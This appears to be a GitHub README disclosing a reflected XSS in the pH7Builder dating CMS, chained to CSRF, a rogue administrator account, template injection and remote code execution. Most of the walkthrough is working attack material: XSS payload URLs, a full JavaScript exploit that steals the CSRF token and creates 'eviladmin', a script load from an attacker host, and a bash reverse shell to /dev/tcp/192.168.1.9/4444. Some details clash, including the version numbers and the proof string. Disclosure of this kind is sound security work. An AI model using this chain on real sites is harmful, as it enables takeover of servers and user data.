# pH7Builder-ReflectedXSS-to-RCE

## Summary

pH7Builder (pH7 Social Dating CMS) through 18.6.0 is affected by a reflected Cross-site Scripting (XSS) vulnerability. The x request parameter is reflected without output encoding into the href attribute of the <link rel="canonical"> element, which is rendered from the {current_url} predefined template variable (Http::currentUrl()) in templates/themes/base/tpl/layout.tpl and the premium theme variant. This lets an unauthenticated remote attacker execute arbitrary JavaScript in the browser of any user who opens a crafted URL such as /login?x="><script src=...>. When the victim is an authenticated administrator, the injected script defeats the CSRF defense by reading the per-form security_token from the admin panel and submitting authenticated requests as the victim: creating a rogue administrator account via /admin123/admin/add, and writing attacker-controlled template markup through the admin file editor /admin123/file/publicEdit?file=templates/themes/base/tpl/layout.tpl. Because the PH7Tpl engine evaluates template expressions, injected {{ system(...) }} markup runs as server-side PHP, producing Server-Side Template Injection and Remote Code Execution. Chained, the unauthenticated reflected XSS escalates to full remote code execution on the host.

Affected version: pH7Builder v19.3.3

## Disclosure & Acknowledgment

An email reporting this vulnerability was sent to the ph7Builder developers on November 10, 2026, following the project's [Security Policy](https://github.com/pH7Software/pH7-Social-Dating-CMS/security).

However, I have not received any response or acknowledgment of my vulnerability report.

Proof:

![Evidence](evidence/image20.png)


## Walkthrough

### Reflected XSS

```
http://localhost/ph7/login?x=%22%3E%3Cimg%20src=x%20onerror=alert(1);%3E
```

![Image 1](evidence/image1.png)

Searching for '<link rel="canonical" href' in the page source:
```
http://localhost/ph7/login?x=">XSS%20Payload
```

![Image 2](evidence/image2.png)

Chain XSS to do CSRF attack and create a new admin:

```
http://localhost/ph7/admin123/admin/add
```

![Image 3](evidence/image3.png)


```
const target = "http://localhost/ph7/admin123/admin/add";

async function exploit() {
    try {
        const response = await fetch(target, {
            credentials: "include"
        });

        const html = await response.text();
        const doc = new DOMParser().parseFromString(html, "text/html");

        const token = doc.querySelector('input[name="security_token"]')?.value;

        if (!token) {
            console.error("No security_token field found");
            return;
        }

        const form = document.createElement("form");
        form.action = target;
        form.method = "POST";

        const fields = {
            submit_add_admin: "form_add_admin",
            security_token: token,
            username: "eviladmin",
            mail: "eviladmin@ph7.local",
            password: "Passw0rd!123",
            first_name: "john",
            last_name: "whatever",
            sex: "male",
            time_zone: "-6"
        };

        for (const [name, value] of Object.entries(fields)) {
            const input = document.createElement("input");
            input.type = "hidden";
            input.name = name;
            input.value = value;
            form.appendChild(input);
        }

        document.body.appendChild(form);
        form.submit();

    } catch (e) {
        console.error("Blocked:", e);
    }
}

exploit();
```


```
http://localhost/ph7/admin123/admin/browse?x="><script src="http://192.168.1.9:9001/csrf.js">
```

![Image 4](evidence/image4.png)

Proof that eviladmin was created:

![Image 5](evidence/image5.png)

Then we can login as eviladmin:

![Image 6](evidence/image6.png)

![Image 7](evidence/image7.png)

![Image 8](evidence/image8.png)

### Reflected XSS to Authenticated/privileged arbitrary file-write to a code execution

```
http://localhost/ph7/admin123/file/publicEdit?file=templates/themes/base/tpl/layout.tpl
```

Load …/file/publicEdit?file=templates/themes/base/tpl/layout.tpl, drop the payload in the beginning and save:
```
{{ echo 'RCE-PROOF-' . (7*7) }}
```

![Image 9](evidence/image9.png)

![Image 10](evidence/image10.png)


To see the output: layout.tpl is the global wrapper, so load any front-end page, the homepage http://localhost/ph7/ or http://localhost/ph7/login, then View Source (Ctrl+U) and search for A7-4-RCE-PROOF-49. If it’s there, PHP executed = RCE confirmed.

![Image 11](evidence/image11.png)

Rev shell payload:

```
{{ system('bash -c "bash -i >& /dev/tcp/192.168.1.9/4444 0>&1"') }}
```

![Image 12](evidence/image12.png)

To trigger the shell, visit:
```
http://localhost/ph7/
```

![Image 13](evidence/image13.png)



### Automation:

Run the script:

```
http://localhost/ph7/admin123/user/browse?x=%22%3E%3Cscript%20src=%22http://192.168.1.9:9001/rce.js%22%3E
```

![Image 12](evidence/image14.png)

Trigger the revshell: 

```
http://localhost/ph7/
```

![Image 13](evidence/image15.png)
